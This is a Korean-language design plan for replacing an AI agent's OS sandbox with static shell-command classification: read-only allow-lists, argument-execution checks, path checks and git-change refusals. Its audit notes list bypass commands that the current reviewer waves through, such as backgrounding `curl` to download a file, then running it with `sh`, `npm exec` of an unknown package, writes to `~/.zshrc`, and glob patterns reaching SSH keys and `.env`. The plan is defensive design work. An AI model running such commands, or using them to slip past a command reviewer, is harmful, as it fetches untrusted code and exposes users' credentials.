# Plan 070: 호스트 명령을 스캔으로 가르고 OS 샌드박스를 걷어낸다

> **Executor instructions**: 이 계획을 단계 순서대로 따른다. 단계마다 Verify 명령을 돌려 기대한 결과를
> 확인한 뒤 다음 단계로 간다. "STOP conditions"에 해당하면 멈추고 보고한다. 임의로 풀지 않는다.
> `plans/README.md`는 고치지 않는다(검토자가 표를 관리한다).
>
> **이 저장소에서 찾을 때는 언제나 `rg --hidden -g '!.git' -g '!node_modules' -g '!**/fixtures/**'`를 쓴다.**
> (`.server` 같은 점 폴더가 있어 `--hidden` 없이는 사용처를 놓친다.)
> **`git stash`를 쓰지 않는다**(worktree 사이에 공유된다). 옛 코드는 `git show <rev>:<path>`로 읽는다.
>
> **시작 기준점 (가장 먼저)**: `BASE=$(git rev-parse HEAD)`를 적어 둔다.
>
> **Drift check (먼저 실행)**: 아래 "Current state"의 발췌를 지금 코드와 맞춰 본다. 공백·줄바꿈의 차이와 ±5줄의
> 위치 차이는 drift가 아니다. `run_command`의 plan, `runScript`의 `runSandboxed` 호출, `routineShellVerdict`의
> `network` 검사, `RunCommandInput`의 필드가 달라졌으면 STOP이다. 069가 merge되지 않았으면 STOP이다.

## Status

- **Priority**: P1
- **Effort**: L
- **Risk**: HIGH (OS가 막아 주던 것을 걷어낸다. 이 계획 뒤에는 승인되거나 읽기로 판정된 스크립트가 사용자 권한
  그대로 돈다. 읽기 판정이 틀리면 묻지 않고 무언가를 바꾼다)
- **Depends on**: 069 (되돌리기 지점이 먼저 있어야 한다)
- **Category**: architecture (권한과 실행 경계)
- **Planned at**: commit `c856de3b`, 2026-12-06

## Why this matters

사용자가 정한 것(2026-12-06):

1. 샌드박스를 걷어낸다. 지키려는 것은 작업 폴더다. 홈 폴더, 로그인 정보, 외부 전송은 OS 차원에서 막지 않는다.
2. 명령은 실행 전에 글을 스캔해 가른다("run_shell 할 커맨드 스캔을 위한 오토모드").
3. `git status` 같은 읽기 성격의 명령은 `ask` 모드에서도 묻지 않는다.

샌드박스의 비용(코드와 기록에서 확인):

- 실행마다 worker thread, 전용 `TMPDIR`, unix 소켓 프록시가 뜬다(`shell/sandbox.ts`의 `runSandboxedBody`).
- 겹친 샌드박스 안에서는 프록시 소켓을 열지 못해 초기화가 실패한다(decisions.md 5396행 근처의 기록).
- 런타임이 연구 미리보기 `0.0.79`에 고정돼 있고 Windows에서 쓰지 못한다.
- `gh`, `docker`, ssh 기반 git이 실패한다. 카드 agent가 `.git`에 쓰지 못해 owner가 대신 commit한다.
- 읽기 차단은 목록 방식이라 목록에 없는 비밀은 읽히고, 허용한 호스트로의 업로드는 막지 못한다.

## Current state

**`run_command`의 입력.** `packages/memory-agent/src/tools/definitions.ts:165-179`:

```
export const RunCommandInput = Schema.Struct({
  script: Schema.NonEmptyString.annotate({ ... }),
  access: Schema.Literals(["read", "write"]).annotate({ ... }),
  network: Schema.optionalKey(
    Schema.Array(NetworkHost).check(Schema.isMaxLength(32)).annotate({ ... }),
  ),
  workdir: ...
```

`save_code_skill`의 sh 프로그램도 `network`를 받는다(definitions.ts:103). `NetworkHost`는 72행이다.

**읽기 호출은 묻지 않는다.** `packages/memory-agent/src/tools/approved.ts:532-544`:

```
        runTool({
          ...runCommandSpec,
          needsApproval,
          // A script that only looks runs in a sandbox that lets it change nothing, so no one is
          // asked about it.
          plan: (input) =>
            Effect.succeed(
              input.access === "read"
                ? CallPlan.Ungated({ params: input })
                : CallPlan.AsGiven<typeof input>(),
            ),
          handler: (input, call) => calls.runCommand(input, call.toolCallId),
        }),
```

**실행.** `approved.ts:189-336`의 `runScript`가 sh 스킬과 `run_command`를 함께 돌린다. `sandboxPolicy`로 정책을 만들고
(264-273) `runSandboxed(setup, runLine)`으로 돌린다(277-290). `SandboxUnavailable`이면 `full` 모드에서만 샌드박스
없이 돈다. `commandRefusal`(110-128)은 `builtin_overlap`과 `network_needs_write`로 거절한다.

**카드의 경로 바꿔 쓰기.** `runScript`는 카드에서 스크립트가 사용자 프로젝트 폴더를 적으면 카드 worktree 경로로
바꿔 돌리고(`mapUserFolderMentions`, 204-214), 바꿀 수 없으면(`!mapsFolder`) `pathWarning`을 붙여 그대로 돌린다
(242-251). 지금은 그때 사용자 폴더에 쓰는 것을 샌드박스가 막는다.

**스킬의 호스트 줄.** `packages/memory-agent/src/skills/code-skills.ts:137-145`의 `networkMarker`
(`# run_skill network:`)와 `scriptNetwork`. 저장할 때 첫 줄로 쓰고(248-251), 모델이 본문에 직접 쓰면 `network_line`으로
거절한다(284-288). `SavedProgram.sh`는 `network`를 가진다(390행).

**검토자.** `packages/memory-agent/src/permissions/classifier.ts`:

- `reviewInstructions`(18-42)의 sh 프로그램 줄(30), `run_command` 줄(33)이 샌드박스와 호스트 목록을 전제한다.
  `run_code` 줄(35)의 "sandbox"는 코드 샌드박스(QuickJS)이고 이 계획이 건드리지 않는다.
- `routineShellVerdictBody`(125-149)는 `network`에 호스트가 있으면 모델 검토로 넘긴다(133행).
- 일상 명령 빠른 경로는 줄에 `;`, 백틱, `$`, 단일 `|`, `sudo`, `-g`가 있으면 모델 검토로 넘긴다(`lineKind`, 99-114).

**스크립트를 글로 읽는 도우미.** `packages/memory-agent/src/shell/script-text.ts`의 `scriptLines`·`scriptSteps`.
파일 머리 주석대로 일부러 느슨하고, 이것만으로 안전을 판단하지 않는다.

**자격 증명 이름.** `packages/memory-agent/src/files/paths.ts`의 `isCredentialPath`(파일 도구가 쓴다)와
`credentialNameGlobs`(155행, 샌드박스의 읽기 금지 규칙에만 쓴다).

**샌드박스 코드와 싣는 곳.**

- `packages/memory-agent/src/shell/sandbox.ts`, `sandbox-worker.ts`, `sandbox-protocol.ts`
- `packages/memory-agent/package.json:54`(`"./sandbox-worker"` export), `:75`(의존성)
- `pnpm-workspace.yaml:64`(catalog), `:115`(zod 주석)
- `apps/agent/scripts/package.ts:215`(런타임 패키지), `:413-414`(worker 번들)
- `packages/memory-agent/src/runtime/resources.ts:19`, `:90`
- `packages/memory-agent/src/files/path-policy.ts:261`의 `writableRoots`(샌드박스만 쓴다)

**샌드박스를 말하는 문구.**

- `tools/definitions.ts:242`(`runCommandSpec.description`), `:172`, `:177`, `:106`
- `tools/approved.ts:65`(`runSkill.description`)
- `agent/chat.ts:316-321`(system 프롬프트의 권한 모드 줄과 "Host commands run in a sandbox…" 줄)
- `workflow/card-capabilities.ts:35`
- `packages/memory-agent/skills/code-skill-writing/SKILL.md:90-101`
- `apps/agent/app/entry/chat/approval.tsx:125-160`(`ShellSkillNetwork`), `:204-220`, `:246-262`

**테스트.** `tests/run-command.test.ts`, `tests/code-skills.test.ts`, `tests/path-policy.test.ts`,
`tests/agents/background-tasks.test.ts`, `tests/permission/program-review.test.ts`, `tests/tool-failure.test.ts`,
`src/permissions/classifier.test.ts`, 그리고 도구 설명이 든 `tests/model/__golden__/requests/*.json`.

**코드 샌드박스는 다른 것이다.** `packages/memory-agent/src/code/`(QuickJS, `CodeSandbox`)와
`providers/tool-policy.ts`의 `ProviderToolSandbox`는 이 계획의 대상이 아니다. 건드리지 않는다.

## 설계 (정한 것, 바꾸지 않는다)

1. **`run_command`는 `script`, `workdir`, `timeoutSeconds`, `yieldMs`, `reason`만 받는다.** `access`와 `network`를
   없앤다. 옛 대화의 습관으로 모델이 두 인자를 보내도 호출은 돈다(남는 인자는 버린다). Step 2의 테스트로 확인한다.
2. **읽기만 하는 스크립트는 어느 권한 모드에서든 묻지 않고 돈다.** `run_command`의 plan이 새 순수 함수
   `looksOnly(script)`가 true일 때 `CallPlan.Ungated`를 준다. 그 밖의 스크립트는 지금의 쓰기 접근과 같은 길이다
   (`ask`는 사용자, `auto`는 빠른 경로와 모델 검토, `full`은 바로).
3. **`looksOnly`는 허용 목록이고, 모르면 false다.** 셸을 다 해석하지 않는다. 아래 "읽기 판정 규칙"에 맞지 않는
   것은 모두 false다. false는 "위험하다"가 아니라 "승인 길로 간다"는 뜻이다.
4. **실행은 `runCommand`로 바로 한다.** worker, 전용 `TMPDIR`, 위반 보고가 없다. 작업 폴더 결정
   (`resolveWorkingDirectory`), 환경 변수 거르기(`commandEnvironment`), 시간 제한, 출력 자르기, 백그라운드 전환은
   그대로다.
5. **스킬의 호스트 목록을 없앤다.** `save_code_skill`의 sh 프로그램은 `script`만 받는다. 저장할 때 호스트 줄을 쓰지
   않고, `network_line` 거절과 `scriptNetwork`, `SavedProgram.sh.network`를 지운다. 이미 저장된 스크립트의 첫 줄
   `# run_skill network: …`은 sh의 주석이라 그대로 두고, 승인 해시도 그대로 맞는다. DB는 바꾸지 않는다.
6. **인자를 명령으로 실행하는 sh 스킬은 저장도 실행도 하지 않는다.** 그 밖의 sh 스킬은 지금처럼 한 번 승인되면
   인자를 바꿔 다시 묻지 않고 돈다. 사용자의 답(2026-12-06): "그런 건 없는 게 맞다. 그런 커맨드가 필요했던 이유는
   코드를 과하게 skill로 만든 경우다." 한 번 쓰는 명령은 이제 `run_command`로 간다.
   - 새 순수 함수 `runsArguments(script)`를 `shell/read-only.ts` 옆에 둔다. `scriptSteps`처럼 단계를 나누고
     (`command`, `exec`, `env`, `time`, `nice`, `nohup`, `sudo` 접두와 `VAR=` 대입은 건너뛴다) 판단한다.
     **허용 목록이다(감사 2026-12-06).** 처음 쓴 막는 목록(`sh`/`bash`/`zsh`/`dash`/`source`/`.`/`xargs`/`eval`과
     프로그램 자리의 `$`)은 `node -e "$1"`, `python -c "$1"`, `awk "$1"`, `timeout 5 "$@"`, `find . "$@"`(`-exec`),
     `rg "$@"`(`--pre`), `git "$@"`(`-c alias.x=!…`), `gh api "$@"`, `pnpm exec "$@"`, `ssh h "$1"`을 놓친다. 펼쳐진 값이
     `-`로 시작하면 옵션이 되므로, 값의 자리만으로는 안전을 알 수 없다. 그래서:
     - 펼침 낱말(`$`나 백틱이 든 낱말)이 프로그램 자리에 있으면 true다(`"$@"`, `$1`, `$CMD`, `` `…` ``). `eval`도 true다.
     - 펼침 낱말이 인자 자리에 있으면, 다음 셋 가운데 하나일 때만 허용하고 그 밖은 모두 true다.
       - 같은 단계에서 글자 그대로의 `--` 낱말 **뒤**에 있다(`git diff -- "$@"`, `vp run eval:memory-lab -- "$1"`).
       - 단계의 프로그램이 아무것도 실행하지 않는 셸 낱말이다: `echo`, `printf`, `[`, `test`, `cd`, `shift`, `exit`,
         `return`, `local`, `case`/`for … in`의 목록. 그리고 `NAME=…` 대입의 오른쪽.
       - 단계의 프로그램이 `node`, `python`, `python3` 중 하나이고, 펼침 낱말 앞에 `-`로 시작하지 않는 글자 그대로의
         스크립트 경로가 있다(`node eval/recall.ts "$@"`: 스크립트 뒤의 인자는 그 스크립트가 받는다). `-e`, `-c`,
         `-p`, `--eval`, `--import`, `--require`, `-r`, `-m`이 있으면 이 예외는 서지 않는다.
   - 인자를 `--` 뒤로 넘기는 것은 false다(`git add -- "$@"`, `exec /usr/bin/tern resolve -- "$id"`). `vp check "$@"`처럼
     `--` 없이 넘기는 것은 이제 true다(값이 `--config=/tmp/x.js`가 될 수 있다).
   - 저장: `save_code_skill`의 sh 프로그램이 true이면 `CodeSkillRejected`의 새 reason `runs_arguments`로 거절한다.
     문장: "This script runs its arguments as a command, so one approval would cover any command. Run a one-off
     command with run_command, or save a script that names the program it runs."
   - 실행: `CodeSkills.runnable`이 sh 스킬의 글에 같은 검사를 해서 같은 reason으로 거절한다. 그래서 이미 정식이 된
     `sh-shell`과 `run-shell-script`(둘 다 `promoted_skills` 표에만 있다. 저장소의 `.agents/skills/sh-shell`은 빈
     폴더이고 추적되지 않는다)는 DB를 고치지 않고도 돌지 않는다. `full` 모드에서도 거절한다.
   - **그런 스킬은 목록에서도 지운다**(사용자, 2026-12-06: "걍 목록에서 지워버리죠"). SQL로는 스크립트를 읽을 수
     없으므로 migration이 아니라 코드로 지운다. `AgentSkills`의 layer를 만들 때 한 번, 한 transaction으로
     `promoted_skills`와 `skill_candidates`의 모든 행을 읽어 `files_json`의 `scripts/run.sh`가 `runsArguments`에
     true인 행을 지운다(`skill_runs`는 `ON DELETE CASCADE`로 함께 지워진다). 지운 개수와 **지운 스킬의 이름과 표
     (`promoted`/`candidate`)를 모두** 로그에 남긴다(`argument_running_skills_removed`, 감사 2026-12-06: 개수만으로는
     무엇이 사라졌는지 사용자가 알 수 없다). 지우기 전에 지울 행의 `name`과 `files_json`을 앱 저장소 폴더의
     `removed-skills/<날짜>.json`에 적는다(되살릴 길). 적기가 실패하면 지우지 않고 로그만 남긴다. 읽기나 지우기가 실패하면 로그만 남기고 앱은 뜬다(실행 때의 거절이 남아
     있다). 이름을 코드에 적지 않는다. 다른 사용자의 DB에 있는 같은 종류의 스킬도 같은 길로 지워진다.
   - 앱이 사용자의 `.agents/skills/<name>`에 써 둔 사본(`copy_sha256`)과 `shell_skill_approvals`의 행은 건드리지
     않는다. 사본이 남아 있어도 실행 때 거절된다.
   - 이것도 글만 보는 검사다. 검토자의 지침(인자가 위험한 명령으로 바뀔 수 있으면 ask)은 그대로 둔다.
7. **카드에서 바꿀 수 없는 사용자 폴더 경로를 적은 스크립트는 거절한다.** 지금은 경고만 붙이고 돌렸고 쓰기는
   샌드박스가 막았다. 이제 막는 것이 없으므로, `pathWarning`을 붙이던 경우(`named`가 있고 `!mapsFolder`)에는 같은
   문장에서 "the sandbox refuses writes there"를 뺀 것으로 호출을 실패시킨다(`refused: true`). 스크립트가 사용자
   폴더에만 있는 경로(`.env`, `node_modules`)를 읽는 경우(`readInUserFolder`)는 지금처럼 돈다.
8. **검토자의 빠른 경로는 넓히지 않고, 좁힌다.** `network` 검사를 지운다. 읽기 명령은 검토자까지 오지 않는다.
   빠른 경로가 안전했던 전제("호스트가 없을 때만 빠른 경로를 타므로 어차피 네트워크가 막힌다", decisions.md 5333행
   근처)는 이 계획으로 사라진다. 그래서 `lineKind`(classifier.ts 99-114)를 좁힌다(감사 2026-12-06, 코드로 확인함:
   지금은 `&&`와 `||`로만 줄을 나눠 `pnpm test & curl -so /tmp/x https://…`, `pnpm test & sh /tmp/x`,
   `npm exec --yes evilpkg`, `pnpm exec curl …`, `pnpm test > ~/.zshrc`가 `routine`이다):
   - 줄에 `&&`가 아닌 `&`, `>`, `<`, `(`, `)`가 있으면 `review`다(지금의 `;`·백틱·`$`·단일 `|` 검사 옆에 더한다).
     줄바꿈은 `scriptLines`가 이미 줄로 나누므로 따로 보지 않는다.
   - `routinePackageCommand`와 `routineToolchainCommand`에서 `exec`를 뺀다.
   - `routineGitCommand`의 `branch`는 읽기 꼴만 받는다: 인자가 없거나 모두 `looksOnly`의 `git branch` 인자 표에 있는
     것. `git branch -D x`, `git branch -f main …`, `git branch new` 는 `review`다. (`fetch`, `pull`은 지금처럼 둔다.)
9. **카드에서는 스크립트가 적은 경로를 실행 전에 풀어 보고, 사본 밖으로 나가면 거절한다**(사용자 제안, 2026-12-06:
   "사전에 실행할 디렉터리를 찾거나, 에이전트마다 pwd를 두고 매번 옮기거나, 매번 resolve"). 새 순수 함수
   `pathsLeaving(script, { cwd, roots })`를 `shell/read-only.ts` 옆에 둔다.
   - `looksOnly`와 같은 방식으로 단계와 낱말을 나눈다.
   - 가상의 pwd를 `cwd`(이미 `resolveWorkingDirectory`가 정한 작업 폴더)에서 시작해 `cd <낱말>` 단계마다 옮긴다.
     `cd`의 인자가 없거나 `-`이면 그 뒤로는 pwd를 모르는 것으로 보고 상대 경로를 검사하지 않는다.
   - 각 조각의 첫 낱말(프로그램)을 뺀 낱말 가운데 `/`가 있거나 `..`이거나 `~`로 시작하는 것을 경로로 본다.
     `--name=value` 꼴이면 `=` 뒤를 본다. `~`는 홈 폴더로 푼다.
   - 그 낱말을 가상의 pwd에 대고 글로만 푼다(`path.resolve`와 같은 계산, 파일 시스템을 읽지 않는다). 결과가
     `roots`(카드 worktree의 root와 임시 폴더들) 가운데 어느 것의 아래도 아니고 `/dev/null`도 아니면 "나간 경로"다.
   - 적용: 보드가 띄운 run(설계 14의 표시가 있는 run. 카드 agent와 검증자)에서, `looksOnly`가 false인 스크립트에
     나간 경로가 하나라도 있으면 실행하지 않고 실패시킨다(`refused: true`). 문장: "This script names a path
     outside this card's folder (<경로>). A card's commands change only its own folder: use paths inside it."
     사용자 폴더 경로를 사본 경로로 바꾼 뒤의 글로 검사하고, 사용자 폴더에만 있어 그대로 둔 경로
     (`readInUserFolder`)는 나간 경로로 세지 않는다.
   - 읽기만 하는 스크립트는 검사하지 않는다(카드는 다른 곳을 읽을 수 있다). 채팅 run에는 적용하지 않는다
     (프로젝트 밖을 바꾸는 명령은 승인과 검토가 본다).
   - 이것은 벽이 아니라 실수를 잡는 장치다. `$`로 만든 경로, 프로그램이 스스로 고르는 경로는 보지 못한다.
     "남는 한계"에 그대로 적는다.
10. **권한 모드의 뜻은 그대로다.** `full`은 검토 없이 돈다. 경로, 자격 증명, `.git`에 대한 파일 도구의 규칙은 어느
    모드에서도 풀리지 않는다.
11. **카드·검증자·충돌 해결자 run에서는 git 상태를 바꾸는 명령을 거절한다**(감사 2026-12-06). 지금은 샌드박스가
    `.git` 쓰기를 막고 owner가 commit한다(`kanban/card-queue.ts`의 `Finished` 갈래). 이 계획 뒤에는 프롬프트 한 줄
    (`kanban/subagent-card-agent.ts`의 `cardInstructions`, `conflictResolverInstructions`)만 남고, `pathsLeaving`은 ref를
    바꾸는 일을 보지 못한다. 그래서 보드가 띄운 run(설계 14의 표시가 있는 run. 충돌 해결자의
    run에도 그 표시를 준다)에서, 스크립트의 어느 단계든 프로그램이 `git`이고 그
    단계가 `looksOnly`의 `git` 규칙(읽기 하위 명령과 그 인자 조건)에 맞지 않으면 실행하지 않고 실패시킨다
    (`refused: true`). 문장: "This card's commands may not change git state (commit, branch, reset, checkout, push,
    tag, merge, rebase…); the owner does that after you finish. Leave your changes in the files." 허용 목록이므로
    `commit`, `branch -D/-f/-m`, `reset`, `checkout -B`, `push`, `tag`, `update-ref`, `rebase`, `merge`, `stash`,
    `add` 모두 걸린다. 다른 프로그램(`pnpm`의 스크립트 등)이 안에서 부르는 git은 보지 못한다(남는 한계).
12. **`looksOnly`는 POSIX sh를 전제한다.** `runtime/host.ts:200-221`은 Windows에서 `cmd.exe`, 그 밖에서는 사용자의
    `$SHELL`로 돈다. Windows(`process.platform === "win32"`)에서는 `run_command`의 plan이 `looksOnly`를 부르지 않고
    언제나 승인 길로 보낸다. POSIX에서 `$SHELL`이 zsh나 fish여도, 그 셸들의 치환 꼴(`$(…)`, `(…)`, `=(…)`, 백틱)은
    "먼저 false" 글자에 걸리므로 그대로 둔다.
13. **"보드가 띄운 run"은 사본에서 돈다는 사실이 아니라 표시로 가린다**(2026-12-06, `docs/t3code-front-design.md`와
    맞춤). 지금 사본에서 도는 run은 카드뿐이라 `project.toolFence?.userRoot`가 곧 카드였다. t3code 연동의 3단계에서
    worktree thread의 채팅 run도 thread의 폴더(사본)에서 돌게 된다. 그 run은 카드가 아니다: 사용자가 그 폴더에서
    commit하고 브랜치를 옮기려고 연 것이다(사용자, 같은 날: "워크트리 있으니까 그쪽을 써야지").
    - `files/paths.ts`의 `ToolFence`에 `readonly boardRun?: true`를 더한다. doc 주석: "The board started this run
      (a card's agent, a verifier, a conflict resolver): the owner commits and merges its work, so its commands may
      not change git state or name paths outside its folder."
    - `kanban/worktree.ts`의 `cardToolProject`가 `boardRun: true`를 준다. 충돌 해결자와 Goal 수준 검증자의 project를
      만드는 곳이 `cardToolProject`를 거치지 않으면 그곳에도 준다(`rg "toolFence:" packages/memory-agent/src`).
    - 설계 10(나간 경로 거절)과 설계 11(git 변경 거절)은 `project.toolFence?.boardRun === true`로 건다.
      `userRoot`는 경로 바꿔 쓰기(`mapUserFolderMentions`, 설계 7)에만 쓴다.
    - 069가 넣은 `checkpoints/work-checkpoints.ts`의 `hookFor`도 같은 표시로 바꾼다(`userRoot !== undefined` →
      `boardRun === true`). 그 주석과 `checkpoints/README.md`의 해당 줄을 함께 고친다. 테스트: `userRoot`만 있고
      `boardRun`이 없는 project의 run은 지점을 찍고 `git commit`이 거절되지 않는다.
    - 순차 모드 카드는 fence가 없어 표시도 없다. 지금과 같다(남는 한계).
14. **ACP로 나가는 승인 요청이 무엇을 왜 묻는지 보인다**(2026-12-06). 사용자는 차후에 에이전트를 t3code나 ACP로만
    구동하려 한다. `acp/agent-bridge.ts`의 `askEditor`(575행 근처)는 제목(`toolView`의 "명령 실행")과 `rawInput`
    (인자 JSON)만 보낸다. Step 4가 고치는 승인 안내는 웹 화면(`approval.tsx`)에만 있어, t3code나 Zed에서는 왜 묻는지도
    스크립트가 어디까지 닿는지도 보이지 않는다.
    - `askEditor`가 `toolCall.content`에 글 블록 하나를 싣는다(ACP `ToolCallContent`의 `{ type: "content", content:
      { type: "text", text } }`. SDK 타입을 읽어 맞춘다). 글은 차례로:
      - `run_command`와 `save_code_skill`의 sh 프로그램이면 스크립트 본문.
      - 그 두 도구와 sh 스킬의 `run_skill`이면 "사용자 권한으로 실행되며, 프로젝트 밖의 파일과 네트워크에도 닿을 수
        있습니다." (Step 4의 웹 문구와 같은 문장. Lingui 메시지 하나를 함께 쓴다.)
      - 검토자가 물은 것이면(`permission_review`의 `payload.reason`) "묻는 이유: <reason>".
    - `askedCall`(222-235행)이 `reason`을 함께 내주게 한다. `tool_call` 갈래와 `relayApprovals`의 승인에는 이유가
      없으면 싣지 않는다.
    - 테스트(`tests/agents/acp-bridge.test.ts` 옆): 검토자가 `ask`로 답한 `run_command`의 승인 요청에 스크립트,
      안내 문장, 이유가 들어 있다.
15. **읽기 스크립트를 묻지 않는 판단은 한 곳에 둔다**(2026-12-06). t3code 연동의 2단계가 Supervised(명령과 파일
    변경마다 묻는다)를 만들 때, 그 모드에서 읽기 명령도 물을지를 한 곳에서 정할 수 있어야 한다.
    `tools/approved.ts`에 `runsUnasked(project, script)` 하나를 두고(`looksOnly`와 설계 12의 Windows 검사를 여기서
    한다) `run_command`의 plan은 이것만 부른다. 지금은 `project`의 권한 모드를 읽지 않는다. doc 주석에 "A mode that
    asks about every command decides here." 한 줄을 둔다.
16. **지금 저장하면 거절될 sh 스킬은 시작 때 함께 지운다**(사용자, 2026-12-06: "셸 실행을 아예 압수했을 때 만들어진
    스킬들이 많아서 지우는 게 맞을 수도 있다", 사본 정리까지 넣자는 데 "ㄱㄱ"). 근거는 decisions.md "호스트 명령은
    접근 수준을 정해 `run_command`로 실행한다 (2026-11-14)"와 "프로젝트가 이미 가진 명령은 목록 하나에 적는다"의
    숫자다: 저장된 sh 스크립트 397개 가운데 141개가 프로젝트 명령의 사본, 82개가 git 조회였다.
    - 저장 거절을 하나 더한다: sh 프로그램의 스크립트가 `looksOnly`에 true이면 `CodeSkillRejected`의 새 reason
      `only_looks`로 거절한다. 문장: "This script only looks, so run_command runs it at once without asking; a skill
      adds nothing. Call run_command with it."
    - 설계 6의 정리(시작 때 한 번, 한 transaction, 지우기 전 백업, 지운 이름을 로그에)가 지우는 조건을 넓힌다.
      `promoted_skills`와 `skill_candidates`의 sh 스킬 가운데 다음 중 하나인 행을 지운다.
      - `runsArguments`가 true (설계 6)
      - `looksOnly`가 true
      - `builtinCoverage`가 값을 준다(모든 단계가 파일 도구로 대체된다. 지금 저장의 `builtin_overlap`)
      - 그 행의 프로젝트 명령 목록에 대해 `listedCoverage`가 값을 준다(지금 저장의 `project_command`.
        `skills/code-skills.ts:516-522`가 쓰는 것과 같은 호출)
    - 백업과 로그에는 행마다 지운 이유(`runs_arguments`, `only_looks`, `builtin_overlap`, `project_command`)를 함께 적는다.
    - 실행 때의 거절(`CodeSkills.runnable`)은 `runs_arguments`에만 둔다. 나머지 셋은 안전 문제가 아니라 겹침이라,
      사용자의 `.agents/skills/`에 남은 사본은 승인돼 있으면 지금처럼 돈다.
    - Windows에서는 `looksOnly`를 쓰지 않으므로(설계 12) `only_looks` 거절과 그 이유의 지우기도 하지 않는다.
    - 명령 목록에 없는 평범한 사본(`vp run typecheck`만 든 스킬인데 목록이 비어 있는 프로젝트)은 남는다. 목록을
      채우는 것은 모델의 일이고, 채워진 뒤의 다음 시작에서 지워진다.

### 읽기 판정 규칙 (`looksOnly`)

새 파일 `packages/memory-agent/src/shell/read-only.ts`. 순수 함수이고 파일 시스템을 읽지 않는다.

**먼저, 스크립트 어디에든 다음이 있으면 false다** (따옴표 안이어도 false다. 지나치게 조심스러운 쪽이 맞다):

- `$`, 백틱, 역슬래시, `(`, `)`, `{`, `}`, `<`
- glob 글자 `*`, `?`, `[` (감사 2026-12-06: `tail -n 99 .en?`, `git diff --no-index /dev/null ~/.ss?/id_*`처럼
  셸이 펼친 뒤의 이름은 `isCredentialPath`가 보지 못한다. 실행 전에 읽을 수 없는 값은 거절하는 것이 기본이다)
- `>`. 다만 낱말 `2>/dev/null`, `>/dev/null`, `2>&1`은 지우고 본다(공백으로 떨어진 낱말일 때만).
- `&&`가 아닌 `&`(위에서 지운 `2>&1`은 뺀다)

**그다음** 줄바꿈, `;`, `&&`, `||`로 단계를 나누고, 단계를 `|`로 나눈다. 빈 줄과 `#`로 시작하는 줄은 뺀다. 낱말은
공백으로 나누되 작은따옴표와 큰따옴표로 묶인 것은 한 낱말이다. 따옴표가 닫히지 않으면 false다.

**모든 조각(파이프의 각 단)이 아래 중 하나여야 true다.** 조각이 하나도 없으면 false다.

- 낱말 가운데 `isCredentialPath`가 참인 것이 있으면 그 조각은 false다(낱말을 경로로 보고 검사한다).
- 첫 낱말이 아닌 낱말이 `/`나 `~`로 시작하거나 `..` 경로 마디를 가지면 그 조각은 false다(`/dev/null`은 뺀다.
  `--name=value` 꼴이면 `=` 뒤를, `rev:path` 꼴이면 `:` 뒤를 본다). 작업 폴더 밖을 읽는 것은 승인 길로 간다
  (감사 2026-12-06: `rg -uu token ~/.config`). 순수 함수라 실제 폴더는 보지 않는다. 상대 경로는 작업 폴더 안이다.
- 첫 낱말이 `NAME=value` 꼴이면 false다(환경 변수가 프로그램의 동작을 바꾼다).
- 첫 낱말에 `/`가 있으면 false다(경로로 부른 프로그램은 표에 없다).
- 준비 단계: `cd <낱말 하나>`, `true`, `:`, `exit`(인자 0–1개), `echo …`, `printf …`, `set`의 인자가 모두 `-`로
  시작하는 것.
- 버전 확인: 프로그램 이름이 `^[A-Za-z0-9._+-]+$`이고 인자가 `--version` 하나뿐인 것. 그리고 `node`, `deno`,
  `python`, `python3`, `ruby`, `go`, `cargo`, `rustc`, `java`, `git`, `vp`에 한해 인자가 `-v`, `-V`, `version`,
  `-version` 하나뿐인 것. **패키지 관리자(`npm`, `pnpm`, `yarn`, `bun`, `corepack`)는 버전 확인에서도 뺀다**(감사
  2026-12-06: `yarn --version`도 저장소의 `.yarnrc.yml`이 가리키는 `yarnPath`나 plugin JS를 돌리고, `pnpm`은
  `.pnpmfile.cjs`를 읽는다. 프로젝트 안의 파일 쓰기는 승인이 없으므로 `ask` 모드에서도 코드 실행으로 이어진다).
- 찾기: `which`, `type`의 인자가 모두 위 이름 꼴인 것. `command -v <이름>`.
- 환경 보기: `pwd`, `whoami`, `id`, `uname …`, `hostname`(인자 없음), `date`(인자가 없거나 `+`로 시작하는 하나).
- 글 거르기와 파일 들여다보기. 인자에 조건이 없는 것: `wc`, `head`, `tail`, `cut`, `tr`, `nl`, `column`, `cat`,
  `ls`, `jq`, `basename`, `dirname`, `realpath`, `stat`, `file`, `du`, `df`, `diff`, `cmp`, `comm`.
  조건이 있는 것:
  - `sort`: `-o`, `--output`, `--compress-program`으로 시작하는 인자가 없다(`--compress-program`은 다른 프로그램을 띄운다).
  - `uniq`: `-`로 시작하지 않는 인자가 하나 이하다(둘째는 출력 파일이다).
  - `tree`: `-o`가 없다(`-o`는 파일에 쓴다).
  - `grep`: `-r`, `-R`, `--recursive`, `--dereference-recursive`, `-d`, `--directories`로 시작하는 인자가 없다.
  - `rg`: `--pre`, `--hostname-bin`, `-u`(`-uu` 등 포함), `--no-ignore`, `--hidden`, `-.`, `--follow`, `-L`로 시작하는
    인자가 없다. (`rg`는 기본으로 작업 폴더를 재귀로 뒤지지만 숨은 파일과 무시된 파일을 건너뛴다. 그 건너뜀을 푸는
    인자만 막는다. 작업 폴더 밖의 경로는 위의 경로 규칙이 막는다.)
  - (감사는 "디렉터리 인자"도 막자고 했다. 순수 함수라 낱말이 디렉터리인지 알 수 없고, 상대 경로는 작업 폴더 안이며
    밖으로 나가는 경로는 위에서 false이므로, 재귀를 켜는 인자를 막는 것으로 대신한다.)
- 패키지 관리자의 목록(`pnpm ls`·`why` 등)은 표에 두지 않는다(위 버전 확인과 같은 이유). 승인 길로 간다.
- `git`: 둘째 낱말이 하위 명령이어야 한다. 그 앞에 옵션이 오면(`-c`, `-C`, `--git-dir`, `--work-tree`,
  `--exec-path` 등) false다. 다만 `--no-pager` 하나는 건너뛴다.
  - 인자 조건 없이(아래 금지 인자만 빼고): `status`, `diff`, `log`, `show`, `blame`, `shortlog`, `describe`,
    `rev-parse`, `rev-list`, `ls-files`, `ls-tree`, `merge-base`, `cat-file`, `name-rev`, `for-each-ref`,
    `show-ref`, `diff-tree`, `count-objects`, `whatchanged`, `grep`.
    금지 인자: `--output`으로 시작하는 것, `--ext-diff`, `grep`에서 `-O`나 `--open-files-in-pager`로 시작하는 것.
  - `branch`: 모든 인자가 `-a`, `-r`, `-v`, `-vv`, `--all`, `--remotes`, `--list`, `--show-current`,
    `--no-color` 중 하나.
  - `tag`: 인자가 없거나 모두 `-l`, `--list`, `-n`으로 시작하는 것, `--sort=`로 시작하는 것.
  - `remote`: 인자가 없거나 `-v` 하나이거나 `get-url <이름>`.
  - `stash`: `list …` 또는 `show …`.
  - `worktree`: `list …`.
  - `reflog`: 인자가 없거나 `show …`.
